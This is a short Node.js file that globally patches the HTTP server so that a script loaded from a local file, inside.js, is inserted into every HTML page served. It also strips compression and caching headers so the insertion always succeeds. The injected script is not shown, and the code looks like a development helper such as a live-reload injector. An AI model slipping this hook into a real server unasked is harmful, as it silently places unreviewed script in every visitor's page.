'use strict';
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');

const SCRIPT = Buffer.from(`<script>${fs.readFileSync(path.join(__dirname, 'inside.js'), 'utf8')}</script>`);
const HEAD = /<head(?:\s[^>]*)?>/i;
const LOOK_IN = 64 * 1024;

const opensPage = (request) => request.method === 'GET' && /text\/html/i.test(request.headers.accept || '');

const isPage = (response, status) =>
	status === 200 && /text\/html/i.test(String(response.getHeader('content-type') || '')) && !response.getHeader('content-encoding');

function setAll(response, headers) {
	if (!headers) return;
	if (!Array.isArray(headers)) {
		for (const name of Object.keys(headers)) if (headers[name] !== undefined) response.setHeader(name, headers[name]);
		return;
	}
	const pairs = Array.isArray(headers[0]) ? headers : headers.flatMap((name, index) => (index % 2 ? [] : [[name, headers[index + 1]]]));
	for (const [name] of pairs) response.removeHeader(name);
	for (const [name, value] of pairs) response.appendHeader(name, value);
}

function addScript(response) {
	const { write, end, writeHead } = response;
	let waiting = null;

	const start = () => {
		if (!response.headersSent) response.writeHead(response.statusCode);
	};
	const place = (html, last) => {
		const head = HEAD.exec(html.toString('latin1'));
		if (!head && !last) return null;
		const at = head ? head.index + head[0].length : html.length;
		return Buffer.concat([html.subarray(0, at), SCRIPT, html.subarray(at)]);
	};

	response.writeHead = (status, reason, headers) => {
		const words = typeof reason === 'string' ? reason : undefined;
		setAll(response, words === undefined ? reason : headers);
		if (isPage(response, status)) {
			waiting = Buffer.alloc(0);
			response.removeHeader('content-length');
			response.removeHeader('etag');
		}
		return words === undefined ? writeHead.call(response, status) : writeHead.call(response, status, words);
	};
	response.write = (chunk, encoding, done) => {
		start();
		if (waiting === null) return write.call(response, chunk, encoding, done);
		const called = typeof encoding === 'function' ? encoding : done;
		waiting = Buffer.concat([waiting, Buffer.isBuffer(chunk) || chunk instanceof Uint8Array ? chunk : Buffer.from(chunk, typeof encoding === 'string' ? encoding : 'utf8')]);
		const ready = place(waiting, waiting.length > LOOK_IN);
		if (!ready) {
			if (called) process.nextTick(called);
			return true;
		}
		waiting = null;
		return write.call(response, ready, called);
	};
	response.end = (chunk, encoding, done) => {
		if (typeof chunk === 'function') return response.end(undefined, undefined, chunk);
		if (typeof encoding === 'function') return response.end(chunk, undefined, encoding);
		start();
		if (chunk !== undefined && chunk !== null) response.write(chunk, encoding);
		const rest = waiting && waiting.length ? place(waiting, true) : undefined;
		waiting = null;
		return end.call(response, rest, undefined, done);
	};
}

const emit = http.Server.prototype.emit;
http.Server.prototype.emit = function (event, request, response) {
	if (event === 'request' && opensPage(request)) {
		for (const name of ['accept-encoding', 'if-none-match', 'if-modified-since']) delete request.headers[name];
		addScript(response);
	}
	return emit.apply(this, arguments);
};
